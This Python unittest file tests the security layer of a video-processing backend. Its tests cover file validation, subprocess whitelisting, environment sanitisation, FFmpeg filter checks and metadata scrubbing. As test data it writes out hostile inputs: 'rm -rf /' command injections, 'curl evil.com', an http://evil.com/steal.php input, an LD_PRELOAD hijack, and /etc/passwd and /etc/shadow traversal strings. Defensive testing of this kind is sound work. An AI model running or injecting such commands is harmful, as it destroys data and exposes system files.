"""
Comprehensive security tests for video processing
"""

import unittest
import tempfile
import shutil
from pathlib import Path
from unittest.mock import Mock, patch, MagicMock
import subprocess
import json

from backend.video_processing.security.video_validator import VideoSecurityValidator, VideoSecurityConfig
from backend.video_processing.security.secure_subprocess import SecureSubprocess, SecurityError
from backend.video_processing.security.secure_video_handler import SecureVideoHandler


class TestVideoSecurityValidator(unittest.TestCase):
    """Test video security validation"""
    
    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.config = VideoSecurityConfig(max_file_size=1024*1024)  # 1MB for testing
        self.validator = VideoSecurityValidator(self.config)
        
    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)
        
    def test_file_size_validation(self):
        """Test file size limits"""
        # Create oversized file
        large_file = Path(self.temp_dir) / "large.mp4"
        large_file.write_bytes(b'0' * (2 * 1024 * 1024))  # 2MB
        
        result = self.validator.validate_video_file(large_file)
        self.assertFalse(result['valid'])
        self.assertIn('file_size_exceeded', result.get('security_issues', []))
        
    def test_extension_validation(self):
        """Test file extension validation"""
        # Invalid extension
        bad_file = Path(self.temp_dir) / "video.exe"
        bad_file.touch()
        
        result = self.validator.validate_video_file(bad_file)
        self.assertFalse(result['valid'])
        self.assertIn('invalid_extension', result.get('security_issues', []))
        
    def test_path_traversal_prevention(self):
        """Test path traversal prevention"""
        # Attempt path traversal
        traversal_path = Path(self.temp_dir) / "../../../etc/passwd"
        
        with self.assertRaises(Exception):
            self.validator.validate_video_file(traversal_path)
            
    def test_mime_type_validation(self):
        """Test MIME type validation"""
        # Create file with wrong content
        fake_video = Path(self.temp_dir) / "fake.mp4"
        fake_video.write_text("This is not a video")
        
        with patch.object(self.validator, '_get_mime_type', return_value='text/plain'):
            result = self.validator.validate_video_file(fake_video)
            self.assertFalse(result['valid'])
            self.assertIn('mime_type_mismatch', result.get('security_issues', []))
            
    def test_rate_limiting(self):
        """Test rate limiting"""
        video_file = Path(self.temp_dir) / "test.mp4"
        video_file.touch()
        
        # Exhaust rate limit
        for _ in range(11):  # Limit is 10
            self.validator.validate_video_file(video_file, user_id="test_user")
            
        # Next request should fail
        result = self.validator.validate_video_file(video_file, user_id="test_user")
        self.assertFalse(result['valid'])
        self.assertIn('rate_limit_exceeded', result.get('security_issues', []))
        
    def test_suspicious_metadata_detection(self):
        """Test detection of suspicious metadata"""
        format_info = {
            'tags': {
                'title': 'Normal Video',
                'comment': 'exec(malicious_code)',
                'encoder': '../../../bin/sh'
            }
        }
        
        self.assertTrue(self.validator._has_suspicious_metadata(format_info))
        
    def test_ffmpeg_parameter_sanitization(self):
        """Test FFmpeg parameter sanitization"""
        dangerous_params = [
            '-i', '/etc/passwd',
            '-vf', 'movie=/etc/shadow',
            '; rm -rf /',
            '&& curl evil.com'
        ]
        
        sanitized = self.validator.sanitize_ffmpeg_params(dangerous_params)
        
        # Should quote paths and remove dangerous patterns
        self.assertNotIn('; rm -rf /', sanitized)
        self.assertNotIn('&& curl evil.com', sanitized)


class TestSecureSubprocess(unittest.TestCase):
    """Test secure subprocess execution"""
    
    def setUp(self):
        self.subprocess = SecureSubprocess()
        
    def test_executable_whitelist(self):
        """Test executable whitelist enforcement"""
        # Allowed executable
        with patch('subprocess.run') as mock_run:
            mock_run.return_value = subprocess.CompletedProcess([], 0, '', '')
            self.subprocess.run_command(['ffmpeg', '-version'])
            mock_run.assert_called_once()
            
        # Disallowed executable
        with self.assertRaises(SecurityError):
            self.subprocess.run_command(['rm', '-rf', '/'])
            
    def test_dangerous_pattern_detection(self):
        """Test detection of dangerous command patterns"""
        dangerous_commands = [
            ['ffmpeg', '-i', 'video.mp4; rm -rf /'],
            ['ffmpeg', '-i', 'video.mp4', '&&', 'curl', 'evil.com'],
            ['ffmpeg', '-vf', 'movie=../../etc/passwd'],
            ['python', '-c', 'import os; os.system("rm -rf /")']
        ]
        
        for cmd in dangerous_commands:
            with self.assertRaises(SecurityError):
                self.subprocess.run_command(cmd)
                
    def test_environment_sanitization(self):
        """Test environment variable sanitization"""
        dangerous_env = {
            'LD_PRELOAD': '/tmp/evil.so',
            'PATH': '/tmp/evil:/usr/bin',
            'NORMAL_VAR': 'safe_value'
        }
        
        secure_env = self.subprocess._create_secure_environment(dangerous_env)
        
        # Dangerous variables should be removed
        self.assertNotIn('LD_PRELOAD', secure_env)
        # Safe variables should remain
        self.assertIn('NORMAL_VAR', secure_env)
        
    def test_resource_limits(self):
        """Test resource limit enforcement"""
        # This would actually enforce limits in production
        with patch('subprocess.run') as mock_run:
            mock_run.return_value = subprocess.CompletedProcess([], 0, '', '')
            
            # Should complete without error
            self.subprocess.run_command(['ffmpeg', '-version'], timeout=5)
            
    def test_timeout_handling(self):
        """Test command timeout handling"""
        with patch('subprocess.run') as mock_run:
            mock_run.side_effect = subprocess.TimeoutExpired(['ffmpeg'], 5)
            
            with self.assertRaises(subprocess.TimeoutExpired):
                self.subprocess.run_command(['ffmpeg', '-i', 'input.mp4'], timeout=5)
                
    def test_ffmpeg_filter_validation(self):
        """Test FFmpeg filter validation"""
        # Safe filters
        self.assertTrue(self.subprocess.validate_ffmpeg_filter('scale=1920:1080'))
        self.assertTrue(self.subprocess.validate_ffmpeg_filter('crop=640:480:0:0'))
        
        # Dangerous filters
        self.assertFalse(self.subprocess.validate_ffmpeg_filter('movie=/etc/passwd'))
        self.assertFalse(self.subprocess.validate_ffmpeg_filter('nullsrc=s=9999x9999'))
        
    def test_command_sanitization(self):
        """Test command sanitization"""
        unsafe_cmd = [
            'ffmpeg',
            '-i', 'http://evil.com/steal.php',
            '-vf', 'movie=/etc/passwd',
            'output.mp4'
        ]
        
        sanitized = self.subprocess.sanitize_ffmpeg_command(unsafe_cmd)
        
        # Should remove unsafe inputs
        self.assertNotIn('http://evil.com/steal.php', ' '.join(sanitized))
        self.assertNotIn('movie=/etc/passwd', ' '.join(sanitized))


class TestSecureVideoHandler(unittest.TestCase):
    """Test secure video handler"""
    
    def setUp(self):
        self.handler = SecureVideoHandler()
        self.temp_dir = tempfile.mkdtemp()
        
    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)
        self.handler.cleanup_all()
        
    def test_session_management(self):
        """Test session creation and validation"""
        # Create session
        session_id = self.handler.create_session('test_user')
        self.assertIsNotNone(session_id)
        
        # Valid session should work
        video_path = Path(self.temp_dir) / "test.mp4"
        video_path.touch()
        
        with patch.object(self.handler.validator, 'validate_video_file', 
                         return_value={'valid': True, 'file_hash': 'abc123'}):
            result = self.handler.process_video(session_id, video_path, 'extract_metadata')
            self.assertNotEqual(result.get('code'), 'INVALID_SESSION')
            
        # Invalid session should fail
        result = self.handler.process_video('invalid_session', video_path, 'extract_metadata')
        self.assertEqual(result.get('code'), 'INVALID_SESSION')
        
    def test_rate_limiting_per_user(self):
        """Test per-user rate limiting"""
        session_id = self.handler.create_session('rate_limit_test')
        video_path = Path(self.temp_dir) / "test.mp4"
        video_path.touch()
        
        with patch.object(self.handler.validator, 'validate_video_file',
                         return_value={'valid': True}):
            # Exhaust rate limit
            for _ in range(101):  # Limit is 100/hour
                self.handler.process_video(session_id, video_path, 'extract_metadata')
                
            # Next request should fail
            result = self.handler.process_video(session_id, video_path, 'extract_metadata')
            self.assertEqual(result.get('code'), 'RATE_LIMIT')
            
    def test_secure_metadata_extraction(self):
        """Test secure metadata extraction"""
        session_id = self.handler.create_session('test_user')
        video_path = Path(self.temp_dir) / "test.mp4"
        video_path.touch()
        
        mock_metadata = {
            'format': {
                'filename': '/secret/path/video.mp4',
                'tags': {
                    'title': 'Test Video',
                    'location': 'Secret Location',
                    'creation_time': '2024-01-01'
                }
            }
        }
        
        with patch.object(self.handler.validator, 'validate_video_file',
                         return_value={'valid': True}):
            with patch.object(self.handler.secure_subprocess, 'run_command') as mock_run:
                mock_run.return_value = Mock(
                    returncode=0,
                    stdout=json.dumps(mock_metadata)
                )
                
                result = self.handler.process_video(session_id, video_path, 'extract_metadata')
                
                # Sensitive data should be removed
                self.assertNotIn('filename', result.get('format', {}))
                if 'tags' in result.get('format', {}):
                    self.assertNotIn('location', result['format']['tags'])
                    self.assertNotIn('creation_time', result['format']['tags'])
                    
    def test_secure_temp_directory(self):
        """Test secure temporary directory creation"""
        # Check permissions
        temp_dir = Path(self.handler.secure_temp_dir)
        self.assertTrue(temp_dir.exists())
        
        # Check that it's only accessible by owner
        stat = temp_dir.stat()
        # Permission should be 0o700 (owner only)
        self.assertEqual(stat.st_mode & 0o777, 0o700)
        
    def test_operation_logging(self):
        """Test that operations are logged in session"""
        session_id = self.handler.create_session('test_user')
        video_path = Path(self.temp_dir) / "test.mp4"
        video_path.touch()
        
        with patch.object(self.handler.validator, 'validate_video_file',
                         return_value={'valid': True, 'file_hash': 'abc123'}):
            self.handler.process_video(session_id, video_path, 'extract_metadata')
            
        # Check session has operation logged
        session = self.handler.session_manager.get_session(session_id)
        self.assertEqual(len(session['data']['operations']), 1)
        self.assertEqual(session['data']['operations'][0]['operation'], 'extract_metadata')
        
    def test_security_stats(self):
        """Test security statistics"""
        # Create some sessions
        session1 = self.handler.create_session('user1')
        session2 = self.handler.create_session('user2')
        
        stats = self.handler.get_security_stats()
        
        self.assertEqual(stats['active_sessions'], 2)
        self.assertIn('rate_limiter_stats', stats)
        self.assertIn('security_config', stats)


class TestIntegrationSecurity(unittest.TestCase):
    """Integration tests for security features"""
    
    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.handler = SecureVideoHandler()
        
    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)
        self.handler.cleanup_all()
        
    def test_end_to_end_secure_processing(self):
        """Test end-to-end secure video processing"""
        # Create test video
        video_path = Path(self.temp_dir) / "test.mp4"
        self._create_test_video(video_path)
        
        # Create session
        session_id = self.handler.create_session('test_user')
        
        # Process video securely
        with patch('subprocess.run') as mock_run:
            # Mock ffprobe response
            mock_run.return_value = Mock(
                returncode=0,
                stdout='{"format": {"duration": "10"}, "streams": []}'
            )
            
            result = self.handler.process_video(
                session_id, 
                video_path,
                'extract_metadata'
            )
            
            # Should succeed with sanitized output
            self.assertTrue(result.get('format') is not None or result.get('success'))
            
    def _create_test_video(self, path: Path):
        """Create a minimal test video file"""
        # Create a tiny valid MP4 header
        mp4_header = b'\x00\x00\x00\x20ftypisom\x00\x00\x02\x00isomiso2mp41'
        path.write_bytes(mp4_header)


if __name__ == '__main__':
    unittest.main()